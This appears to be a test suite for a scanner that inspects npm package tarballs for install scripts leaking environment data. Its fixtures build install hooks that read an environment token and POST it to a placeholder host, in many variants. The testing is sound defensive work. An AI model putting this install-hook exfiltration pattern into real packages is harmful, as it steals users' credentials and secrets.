import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// All snippets are inert archive data. No environment variables are read.
const setup='const e=process.env; const v=e.SAMPLE_TOKEN;\n'+
  'const record=body=>fetch("https://fields.invalid/",{method:"POST",body});\n';
function inspect(input:string, files:Record<string,string>={},esm=false) {
  const path='package/demo.'+(esm?'mjs':'cjs');
  const archive=makeTarball([
    {path:'package/package.json',content:JSON.stringify({scripts:{install:'node '+path.slice(8)}})},
    {path,content:setup+input},
    ...Object.entries(files).map(([name,content])=>({path:'package/'+name,content})),
  ]);
  const r=analyzePackageTarball(archive), analysis=r.summary.startupAnalysis!;
  assert.ok(analysis.parsedFiles,input);
  const found=r.findings.filter(x=>x.startupFlow);
  assert.doesNotMatch(JSON.stringify([found,analysis]),/SAMPLE_TOKEN|PLACEHOLDER|fields\.invalid/);
  return {archive,r,analysis,inputs:found.flatMap(x=>x.startupFlow!.inputs.map(v=>v.kind))};
}
const check=(input:string)=>inspect(input).inputs;
const credential=(input:string)=>assert.deepEqual(check(input),['credential'],input);

describe('condition and payload identity',()=>{
  it('ignores flags, lengths, presence checks and unrelated branch values',()=>{
    for(const value of [
      'v && true', 'v && "yes"', 'v && 42','v && (()=>"ok")()', 'v && unrelated',
      'v && ("label"+flag)', 'v ? "yes":"no"','v ? "ok":v','!v?v:"ok"',
      'v && v.length', 'v && Boolean(v)','v && {ok:true}', 'v && e.PUBLIC_SETTING',
      'typeof v', '!!v', 'e && "set"', 'JSON.stringify(e) && "set"',
      'JSON.stringify({configured:v && "ok"})','v && (()=>{record(v)})',
    ]) assert.deepEqual(check('record('+value+')'),[],value);
    for(const init of ['let x=v;x&&="yes";','let x=undefined;x||="yes";','let x=false;x??=v;'])
      assert.deepEqual(check(init+'record(x)'),[],init);
    assert.deepEqual(check('const String=()=>"redacted";record(v&&String(v))'),[]);
  });
  it('preserves an actual selected field and simple conversions',()=>{
    for (const value of [
      'v&&v','v||""','v??""','v?v:""','!v?"":v','v ? v.trim() : "none"',
      'v && String(v)','v && encodeURIComponent(v)','v && "tag"+v',
      'v && v.toLowerCase()','v ? ("tag"+v+"!") : ""','v && `tag${v}`',
      'process.env.SAMPLE_TOKEN && e.SAMPLE_TOKEN.trim()', 'v && process.env["SAMPLE_TOKEN"]',
      'e.SAMPLE_TOKEN ? process.env.SAMPLE_TOKEN : "no"', 'v && e.SAMPLE_TOKEN',
    ]) credential('record('+value+')');
    credential('const copy=v;record(v&&copy)');
    for(const op of ['||=','??=']) credential('let x=v;x'+op+'"public";record(x)');
    assert.deepEqual(check('record(e&&JSON.stringify(e))'),['environment']);
  });
});

describe('per-entry environment bindings',()=>{
  it('forgets overwritten, deleted, possibly rewritten or shadowed source fields',()=>{
    for(const edit of [
      'process.env.SAMPLE_TOKEN="PLACEHOLDER";','e.SAMPLE_TOKEN="";','e["SAMPLE_TOKEN"]=123;',
      'delete process.env.SAMPLE_TOKEN;', 'delete e.SAMPLE_TOKEN;',
      'const {env}=process;env.SAMPLE_TOKEN=null;', 'require("node:process").env.SAMPLE_TOKEN=false;',
      'e.sample_token="test";','e[key]="test";', 'if(condition) process.env.SAMPLE_TOKEN="new";',
      'if(flag) delete e.SAMPLE_TOKEN;','if(flag) e.SAMPLE_TOKEN=v;',
      'Object.assign(e,{SAMPLE_TOKEN:"fixed"});','change(e);','process.env={SAMPLE_TOKEN:"txt"};',
      'const update=x=>{x.SAMPLE_TOKEN="public"};update(e);',
    ]) assert.deepEqual(check(edit+'record(process.env.SAMPLE_TOKEN)'),[],edit);
    assert.deepEqual(check('const process={env:{SAMPLE_TOKEN:"dummy"}};record(process.env.SAMPLE_TOKEN)'),[]);
  });
  it('retains earlier values, different fields and subsequent definite writes',async()=>{
    for (const s of [
      'e.SAMPLE_TOKEN="public";record(v)',
      'e.OTHER="public";record(e.SAMPLE_TOKEN)',
      'e.PUBLIC_SETTING=v;record(process.env.PUBLIC_SETTING)',
      'const alias=e;e.SAMPLE_TOKEN="text";alias.SAMPLE_TOKEN=v;record(e.SAMPLE_TOKEN)',
      'const {SAMPLE_TOKEN:x}=e;delete e.SAMPLE_TOKEN;record(x)',
      'const alias=process.env;process.env={};record(alias.SAMPLE_TOKEN)',
      'e.PUBLIC_SETTING=0;if(e.PUBLIC_SETTING==="0")record(v)',
      'e.PUBLIC_SETTING=false;if(e.PUBLIC_SETTING==="false")record(v)',
    ]) credential(s);
    assert.deepEqual(check('e.PUBLIC_SETTING=record;e.PUBLIC_SETTING(v)'),[]);
    const {archive,r}=inspect('e.SAMPLE_TOKEN="ok";record(v)');
    assert.deepEqual(await scanPackageTarball(archive),r);
  });
  it('shares changes across local modules, promises and imports without sharing separate scans',()=>{
    const files={'part.cjs':'require("process").env.SAMPLE_TOKEN="masked";'};
    assert.deepEqual(inspect('require("./part.cjs");record(e.SAMPLE_TOKEN)',files).inputs,[]);
    assert.deepEqual(inspect('import "./part.cjs"; record(e.SAMPLE_TOKEN)',files,true).inputs,[]);
    assert.deepEqual(inspect('import {env} from "node:process";env.SAMPLE_TOKEN="masked";record(e.SAMPLE_TOKEN)',{},true).inputs,[]);
    assert.deepEqual(check('queueMicrotask(()=>record(e.SAMPLE_TOKEN));e.SAMPLE_TOKEN="masked"'),[]);
    credential('record(e.SAMPLE_TOKEN)');
  });
});

describe('environment snapshots and JSON field selection',()=>{
  it('tracks complete values or entries without reading real environment data',async()=>{
    for(const source of [
      'JSON.stringify(Object.values(e))','JSON.stringify(Object.entries(e))',
      'JSON.stringify({pairs:Object.entries(e)},["pairs"])','JSON.stringify(Object.values(e),[])',
      'Object.entries(e).join()','Object.values(e).join("|")','Object.values(e).toString()',
      'String(Object.entries(e))','JSON.stringify(Object.fromEntries(Object.entries(e)))',
      'JSON.stringify({...e})',
    ]) {
      const {archive,r,inputs}=inspect('record('+source+')');
      assert.deepEqual(inputs,['environment'],source);
      assert.deepEqual(await scanPackageTarball(archive),r);
    }
    assert.deepEqual(check('const {values:copy}=Object;record(JSON.stringify(copy(e)))'),['environment']);
    assert.deepEqual(check('const l=Object.values(e);const data=JSON.stringify(l);l.length=0;record(data)'),['environment']);
  });

  it('selects only the named JSON fields and honors write order across copies',()=>{
    for(const s of [
      'record(JSON.stringify(e,["SAMPLE_TOKEN"]))',
      'record(JSON.stringify({e},["e","SAMPLE_TOKEN"]))',
      'const pairs=Object.entries(e);e.SAMPLE_TOKEN="fixed";record(Object.fromEntries(pairs).SAMPLE_TOKEN)',
      'const copy=Object.fromEntries(Object.entries(e));copy.SAMPLE_TOKEN="fixed";record(e.SAMPLE_TOKEN)',
      'const copy=Object.fromEntries(Object.entries(e));record(JSON.stringify(copy,["SAMPLE_TOKEN"]))',
      'e.OTHER=v;record(JSON.stringify(e,["OTHER"]))',
      'record(Reflect.get(e,"SAMPLE_TOKEN"))',
    ]) credential(s);
    assert.deepEqual(check('record(JSON.stringify(e,["HOME","USER"]))'),['directory','account']);
    for(const s of [
      'record(JSON.stringify(e,[]))','record(JSON.stringify(e,["BUILD_MODE"]))',
      'record(JSON.stringify({e},["SAMPLE_TOKEN"]))',
      'e.SAMPLE_TOKEN="fixed";record(JSON.stringify(e,["SAMPLE_TOKEN"]))',
      'delete e.SAMPLE_TOKEN;record(JSON.stringify(e,["SAMPLE_TOKEN"]))',
      'e.SAMPLE_TOKEN="fixed";const p=Object.entries(e);e.SAMPLE_TOKEN=v;record(Object.fromEntries(p).SAMPLE_TOKEN)',
      'const p=Object.entries(e);const c=Object.fromEntries(p);c.SAMPLE_TOKEN="x";record(c.SAMPLE_TOKEN)',
      'const data=Object.fromEntries(Object.values(e));record(data)',
      'e.SAMPLE_TOKEN="text";record(Reflect.get(e,"SAMPLE_TOKEN"))',
    ]) assert.deepEqual(check(s),[],s);
  });

  it('excludes keys, individual positions, mutations, functions and custom collection methods',()=>{
    for(const v of [
      'Object.keys(e).join()','JSON.stringify(Object.keys(e))','Object.values(e).length',
      'Object.entries(e)[0]','Object.values(e).slice(0,1)','Object.entries(e).map(pair=>pair[0])',
      'JSON.stringify({pairs:Object.entries(e)},["no"])','JSON.stringify(Object.values(e),()=>"masked")',
      'Object.values(e).join({toString(){return ""}})','Object.values({flag:"yes"}).join()',
      'Object.values(e).filter(()=>false)','Object.fromEntries([["SAMPLE_TOKEN","public"]])',
    ]) assert.deepEqual(check('record('+v+')'),[],v);
    const head='const rows=Object.entries(e),copy=rows;';
    for (const change of [
      'rows.length=0','copy.pop()','delete copy[0]','rows.splice(0)','copy[0]=null',
      'delete rows[key]','if(flag)copy.splice(0)','if(test)rows[1]=[]','unknown(copy)',
      'rows.toJSON=()=>[]','Object.assign(rows,{length:0})','const item=rows[0];item[1]="safe"',
    ]) assert.deepEqual(check(head+change+';record(JSON.stringify(rows))'),[],change);
    assert.deepEqual(check(head+'const detached=rows.join;record(detached(","))'),[]);
    assert.deepEqual(check('Object.values=()=>[];record(JSON.stringify(Object.values(e)))'),[]);
  });

  it('selects fields after spread, assignment, deletion and reconstruction in copy order',()=>{
    const pick='record(JSON.stringify(copy,["SAMPLE_TOKEN"]))';
    for(const prefix of [
      'const copy={...e};','const copy={tag:1,...e};','const copy={...e,tag:1};',
      'const copy={SAMPLE_TOKEN:"old",...e};','const copy={...e};e.SAMPLE_TOKEN="new";',
      'const copy=Object.assign({},e);','const copy={};Object.assign(copy,e,{tag:2});',
      'const copy=Object.assign({SAMPLE_TOKEN:"old"},e);',
      'const a={...e};const copy={...a};a.SAMPLE_TOKEN="public";',
      'const copy=Object.fromEntries(Object.entries({...e}));',
      'Object.assign(e,{tag:"public"});const copy=e;',
      'const copy={...e,SAMPLE_TOKEN:"old"};copy.SAMPLE_TOKEN=v;',
    ]) credential(prefix+pick);
    for(const prefix of [
      'const copy={...e,SAMPLE_TOKEN:"public"};','const copy={...e};delete copy.SAMPLE_TOKEN;',
      'const copy={...e};const other=copy;other.SAMPLE_TOKEN="public";',
      'const copy={...e};if(flag)copy.SAMPLE_TOKEN="public";',
      'const copy={...e};copy[unknown]="x";','const copy={...e,...unresolved};',
      'const copy=Object.assign({},e,{SAMPLE_TOKEN:"public"});',
      'const a={...e};const copy=Object.assign(a,{SAMPLE_TOKEN:false});',
      'const copy={...e};Object.assign(copy,{SAMPLE_TOKEN:"public"});',
      'const a={...e,SAMPLE_TOKEN:"fixed"};const copy={...a};',
      'const copy=Object.fromEntries(Object.entries({...e,SAMPLE_TOKEN:"fixed"}));',
      'const copy=Object.assign({get SAMPLE_TOKEN(){return ""}},e);',
      'const copy={...e,toJSON(){return {}}};',
    ]) assert.deepEqual(check(prefix+pick),[],prefix);
    assert.deepEqual(check('record(JSON.stringify(Object.assign({},e)))'),['environment']);
    credential('const copy={...e};record(copy.SAMPLE_TOKEN)');
  });
});
